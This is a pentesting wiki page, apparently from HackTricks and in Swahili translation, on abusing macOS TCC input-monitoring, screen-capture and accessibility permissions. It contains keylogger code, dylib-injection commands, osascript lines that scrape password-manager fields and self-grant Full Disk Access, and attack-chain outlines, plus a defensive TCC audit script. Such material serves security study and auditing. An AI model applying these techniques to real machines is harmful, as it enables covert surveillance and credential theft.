# <span class="translation-source-anchor" id="macos-input-monitoring-screen-capture--accessibility-abuse"></span>Matumizi Mabaya ya Ufuatiliaji wa Ingizo, Kunasa Skrini na Ufikivu katika macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Muhtasari

Huduma tatu zinazohusiana za TCC hudhibiti jinsi programu zinavyoweza kutazama na kuingiliana na kipindi cha mtumiaji cha eneo-kazi:

| Huduma ya TCC | Ruhusa | Uwezo |
|---|---|---|
| `kTCCServiceListenEvent` | **Ufuatiliaji wa Ingizo** | Kusoma matukio yote ya kibodi na kipanya katika mfumo mzima (kunasa mibofyo ya vitufe) |
| `kTCCServicePostEvent` | **Uingizaji wa Ingizo** | Kuingiza matukio bandia ya kibodi na kipanya |
| `kTCCServiceScreenCapture` | **Kunasa Skrini** | Kusoma bafa ya skrini, kupiga picha za skrini, kurekodi skrini |
| `kTCCServiceAccessibility` | **Ufikivu** | Kudhibiti programu nyingine kupitia API ya AXUIElement, kusoma vipengele vya kiolesura cha mtumiaji |

Ruhusa hizi ni **mchanganyiko hatari zaidi** katika macOS — kwa pamoja hutoa:
- Kunasa mibofyo yote ya vitufe (manenosiri, ujumbe, kadi za mkopo)
- Kurekodi skrini kwa maudhui yote yanayoonekana
- Kuingiza ingizo bandia (kubofya vitufe, kuidhinisha visanduku vya mazungumzo)
- Udhibiti kamili wa kiolesura cha picha unaolingana na ufikiaji wa kimwili

---

## <span class="translation-source-anchor" id="input-monitoring-ktccservicelistenevent"></span>Ufuatiliaji wa Ingizo (kTCCServiceListenEvent)

### <span class="translation-source-anchor" id="how-it-works"></span>Jinsi Inavyofanya Kazi

macOS hutumia **`CGEventTap` API** ili kuruhusu michakato kunasa matukio ya ingizo kutoka kwenye mfumo wa matukio wa Quartz. Mchakato wenye ruhusa ya ListenEvent unaweza kuunda kichujio cha matukio kinachopokea **kila tukio la kibodi na kipanya** kabla au baada ya kufika kwenye programu lengwa.<sup>[[1]](#references)</sup>

```objc
// Create an event tap that captures all key-down events
CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventFlagsChanged);

CFMachPortRef tap = CGEventTapCreate(
    kCGSessionEventTap,        // Tap at the session level (all apps)
    kCGHeadInsertEventTap,     // Insert before the event reaches the app
    kCGEventTapOptionListenOnly, // Listen only (don't modify events)
    mask,
    eventCallback,             // Callback receives every matching event
    NULL
);

// The callback receives every keyDown in the entire session:
CGEventRef eventCallback(CGEventTapProxy proxy, CGEventType type,
                         CGEventRef event, void *userInfo) {
    UniChar chars[4];
    UniCharCount len;
    CGEventKeyboardGetUnicodeString(event, 4, &len, chars);
    // chars now contains what the user typed
    return event;
}
```

### <span class="translation-source-anchor" id="finding-entitled-binaries"></span>Kutafuta Faili Bianari Zenye Haki

```bash
# Find processes with input monitoring TCC grants
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"

# System-level grants
sudo sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"
```

### <span class="translation-source-anchor" id="attack-keylogging-via-code-injection"></span>Shambulio: Kunasa Mibofyo ya Vitufe Kupitia Uingizaji wa Msimbo

Ikiwa faili ya binary yenye ruhusa ya ListenEvent pia ina **uthibitishaji wa maktaba uliozimwa** au **inaruhusu vigezo vya mazingira vya DYLD**, mshambulizi anaweza kuingiza dylib inayosajili CGEventTap:

```bash
# Check if the target allows code injection
codesign -d --entitlements - /path/to/input-monitor-app 2>&1 | \
  grep -E "allow-dyld|disable-library-validation"

# If both are present, inject a keylogger dylib:
DYLD_INSERT_LIBRARIES=/tmp/keylogger.dylib /path/to/input-monitor-app
```

Dylib iliyoingizwa hurithi idhini ya TCC ya ListenEvent ya mchakato lengwa na kunasa mibofyo yote ya vitufe.

### <span class="translation-source-anchor" id="attack-credential-harvesting"></span>Shambulio: Uvunaji wa Vitambulisho vya Kuingia

Programu ya kisasa ya kunasa vitufe inaweza kuoanisha mibofyo ya vitufe na programu inayotumika:

```objc
// Get the frontmost application to contextualize keystrokes
NSRunningApplication *frontApp = [[NSWorkspace sharedWorkspace] frontmostApplication];
NSString *appName = frontApp.localizedName;

// If appName is "Safari" or "Chrome" and the URL bar contains a login page,
// the next typed sequence is likely a password
```

---

## <span class="translation-source-anchor" id="input-injection-ktccservicepostevent"></span>Kuingiza Matukio (kTCCServicePostEvent)

### <span class="translation-source-anchor" id="how-it-works-1"></span>Jinsi Inavyofanya Kazi

Ruhusa ya PostEvent huruhusu kuunda kichunguzi cha matukio kwa kutumia **`kCGEventTapOptionDefault`** (inaweza kurekebisha/kuingiza matukio) badala ya ListenOnly.<sup>[[1]](#references)</sup> Hili huwezesha:

```objc
// Inject a keystroke
CGEventRef keyDown = CGEventCreateKeyboardEvent(NULL, kVK_Return, true);
CGEventRef keyUp = CGEventCreateKeyboardEvent(NULL, kVK_Return, false);
CGEventPost(kCGSessionEventTap, keyDown);
CGEventPost(kCGSessionEventTap, keyUp);

// Inject a mouse click at coordinates
CGEventRef click = CGEventCreateMouseEvent(NULL, kCGEventLeftMouseDown,
                                           CGPointMake(100, 200),
                                           kCGMouseButtonLeft);
CGEventPost(kCGSessionEventTap, click);
```

### <span class="translation-source-anchor" id="attack-automated-tcc-prompt-approval"></span>Shambulio: Kuidhinisha Kiotomatiki Kidokezo cha TCC

Kwa PostEvent, mshambulizi anaweza **kuiga kubofya "Ruhusu"** kwenye vidirisha vya ruhusa vya TCC:

```bash
# Using cliclick (if available) or direct CGEvent injection:
# 1. Trigger a TCC prompt for the malware
# 2. Wait for the dialog to appear
# 3. Inject a mouse click on the "Allow" button coordinates
# 4. Malware now has the requested permission
```

---

## <span class="translation-source-anchor" id="screen-capture-ktccservicescreencapture"></span>Kunasa Skrini (kTCCServiceScreenCapture)

### <span class="translation-source-anchor" id="how-it-works-2"></span>Jinsi Inavyofanya Kazi

Ruhusa ya kunasa skrini huruhusu kusoma bafa ya onyesho kwa kutumia:
- **`CGWindowListCreateImage`** — kunasa dirisha lolote au skrini nzima
- **`ScreenCaptureKit`** (macOS 12.3+) — API ya kisasa ya kutiririsha maudhui ya skrini<sup>[[3]](#references)</sup>
- **`CGDisplayStream`** — kunasa skrini kwa kasi ya maunzi

```objc
// Capture the entire main display
CGImageRef screenshot = CGWindowListCreateImage(
    CGRectInfinite,
    kCGWindowListOptionOnScreenOnly,
    kCGNullWindowID,
    kCGWindowImageDefault
);
// screenshot contains everything visible on screen
```

### <span class="translation-source-anchor" id="finding-screen-capture-clients"></span>Kutafuta Wateja wa Kunasa Skrini

```bash
# TCC database query
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceScreenCapture';"

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE tccPermsStr LIKE '%kTCCServiceScreenCapture%';"
```

### <span class="translation-source-anchor" id="attack-credential-capture-via-ocr"></span>Shambulio: Kunasa Vitambulisho vya Kuingia kwa OCR

Mchakato wa kunasa skrini ulioingiziwa unaweza kunasa fremu mara kwa mara na kutumia OCR kutoa manenosiri:

```bash
# Basic screen capture from a process with the TCC grant
screencapture -x /tmp/screen.png

# Capture a specific window (by window ID)
screencapture -x -l <windowID> /tmp/window.png
```

> [!WARNING]
> Kuanzia **macOS Sonoma**, kunasa skrini huonyesha **kiashirio kinachoendelea kuonekana** kwenye upau wa menyu. Katika matoleo ya zamani, kurekodi skrini kunaweza kufanyika bila kuonekana kabisa. Hata hivyo, kunasa fremu moja kwa muda mfupi kunaweza bado kutotambuliwa na watumiaji.

### <span class="translation-source-anchor" id="attack-session-recording"></span>Shambulio: Kurekodi Kipindi

Kurekodi skrini mfululizo hutoa rekodi kamili ya kipindi cha mtumiaji inayoweza kuchezwa tena:

```objc
// Using ScreenCaptureKit for streaming capture (macOS 12.3+)
// This captures frames continuously with minimal CPU impact
SCStreamConfiguration *config = [[SCStreamConfiguration alloc] init];
config.width = 1920;
config.height = 1080;
config.minimumFrameInterval = CMTimeMake(1, 5); // 5 FPS
// Stream captures everything: passwords, documents, private messages
```

---

## <span class="translation-source-anchor" id="accessibility-ktccserviceaccessibility"></span>Ufikiaji (kTCCServiceAccessibility)

### <span class="translation-source-anchor" id="how-it-works-3"></span>Jinsi Inavyofanya Kazi

Ufikiaji huruhusu kudhibiti programu nyingine kupitia **AXUIElement API**.<sup>[[2]](#references)</sup> Mchakato wenye ruhusa za ufikiaji unaweza:

1. **Soma** kipengele chochote cha kiolesura katika programu yoyote (sehemu za maandishi, lebo, vitufe, menyu)
2. **Bofya** vitufe na utumie vidhibiti
3. **Andika** maandishi kwenye sehemu yoyote ya maandishi
4. **Navigua** menyu na visanduku vya mazungumzo
5. **Kusanya** data inayoonyeshwa kutoka kwa programu yoyote inayoendeshwa

```objc
// Get the frontmost application
AXUIElementRef app = AXUIElementCreateApplication(pid);

// Get its windows
CFArrayRef windows;
AXUIElementCopyAttributeValue(app, kAXWindowsAttribute, (CFTypeRef *)&windows);

// Read a text field's value
AXUIElementRef textField = /* find the text field */;
CFTypeRef value;
AXUIElementCopyAttributeValue(textField, kAXValueAttribute, &value);
// value contains whatever text is displayed in the field
```

### <span class="translation-source-anchor" id="attack-self-granting-tcc-permissions"></span>Shambulio: Kujipa Ruhusa za TCC

Matumizi mabaya hatari zaidi ya ufikivu ni **kuelekeza kwenye Mipangilio ya Mfumo ili kujipa programu hasidi ruhusa za ziada**.<sup>[[4]](#references)</sup>

```bash
# Using osascript with accessibility access:
# Navigate to Privacy & Security > Full Disk Access
osascript -e '
tell application "System Settings"
    activate
    delay 1
end tell
tell application "System Events"
    tell process "System Settings"
        -- Navigate to Privacy & Security
        -- Click the lock to authenticate
        -- Toggle on Full Disk Access for the malware
    end tell
end tell'
```

### <span class="translation-source-anchor" id="attack-cross-application-data-scraping"></span>Shambulio: Kukusanya Data kutoka Programu Nyingine

```bash
# Read data from any application's UI
osascript -e 'tell application "System Events" to get value of text field 1 of window 1 of process "Safari"'

# Get all visible window titles
osascript -e 'tell application "System Events" to get name of every window of every process whose visible is true'

# Scrape password manager display (if unlocked and visible)
osascript -e 'tell application "System Events" to get value of every text field of window 1 of process "1Password"'
```

### <span class="translation-source-anchor" id="attack-automated-user-actions"></span>Shambulio: Vitendo vya Kiotomatiki vya Mtumiaji

```bash
# Click a specific UI element
osascript -e '
tell application "System Events"
    tell process "Finder"
        click button "Allow" of window 1
    end tell
end tell'

# Type text into focused field
osascript -e 'tell application "System Events" to keystroke "malicious command"'
osascript -e 'tell application "System Events" to key code 36' -- Press Enter
```

---

## <span class="translation-source-anchor" id="attack-chains"></span>Misururu ya Mashambulizi

### <span class="translation-source-anchor" id="chain-input-monitoring--screen-capture--complete-surveillance"></span>Msururu: Ufuatiliaji wa Ingizo + Kunasa Skrini = Upelelezi Kamili

```
1. Inject into binary with ListenEvent + ScreenCapture
2. CGEventTap captures all keystrokes
3. Periodic screen captures provide visual context
4. Correlate: keystroke timing + active window + screen content
5. Result: passwords, private messages, financial data
```

### <span class="translation-source-anchor" id="chain-accessibility--postevent--full-remote-control"></span>Msururu: Ufikivu + PostEvent = Udhibiti Kamili wa Mbali

```
1. Inject into binary with Accessibility + PostEvent
2. Use AXUIElement to read current screen state
3. Use CGEventPost to inject keystrokes and clicks
4. Navigate System Settings to grant more permissions
5. Open Terminal, type commands as if the user did it
6. Result: equivalent to physical keyboard/mouse access
```

### <span class="translation-source-anchor" id="chain-accessibility--self-grant-cameramic--surveillance"></span>Msururu: Ufikivu → Kujipa Ruhusa za Kamera/Mikrofoni → Upelelezi

```
1. Start with only Accessibility permission
2. Open System Settings > Privacy & Security > Camera
3. Use accessibility API to toggle camera access for malware
4. Repeat for Microphone, Screen Recording, Full Disk Access
5. Malware now has full surveillance capabilities
6. Result: one TCC permission escalates to total control
```

---

## <span class="translation-source-anchor" id="detection--enumeration"></span>Ugunduzi na Uorodheshaji

```bash
#!/bin/bash
echo "=== TCC Input/Screen/Accessibility Audit ==="

for db in "$HOME/Library/Application Support/com.apple.TCC/TCC.db" "/Library/Application Support/com.apple.TCC/TCC.db"; do
  echo -e "\n[*] Database: $db"
  for svc in kTCCServiceListenEvent kTCCServicePostEvent kTCCServiceScreenCapture kTCCServiceAccessibility; do
    echo "  $svc:"
    sqlite3 "$db" "SELECT '    ' || client || ' (auth=' || auth_value || ')' FROM access WHERE service='$svc' AND auth_value=2;" 2>/dev/null
  done
done

echo -e "\n[*] Processes with injectable + input monitoring:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE tccPermsStr LIKE '%kTCCServiceListenEvent%'
  AND (noLibVal=1 OR allowDyldEnv=1);" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Apple Developer — Miguso ya Matukio](https://developer.apple.com/documentation/coregraphics/quartz_event_services)
- [2] [Apple Developer — API ya Ufikivu](https://developer.apple.com/documentation/applicationservices/axuielement_h)
- [3] [Msanidi wa Apple — ScreenCaptureKit](https://developer.apple.com/documentation/screencapturekit)
- [4] [Objective-See — Matukio sintetiki na usalama wa kiolesura cha mtumiaji kwenye macOS](https://objective-see.org/blog/blog_0x36.html)

{{#include ../../../banners/hacktricks-training.md}}
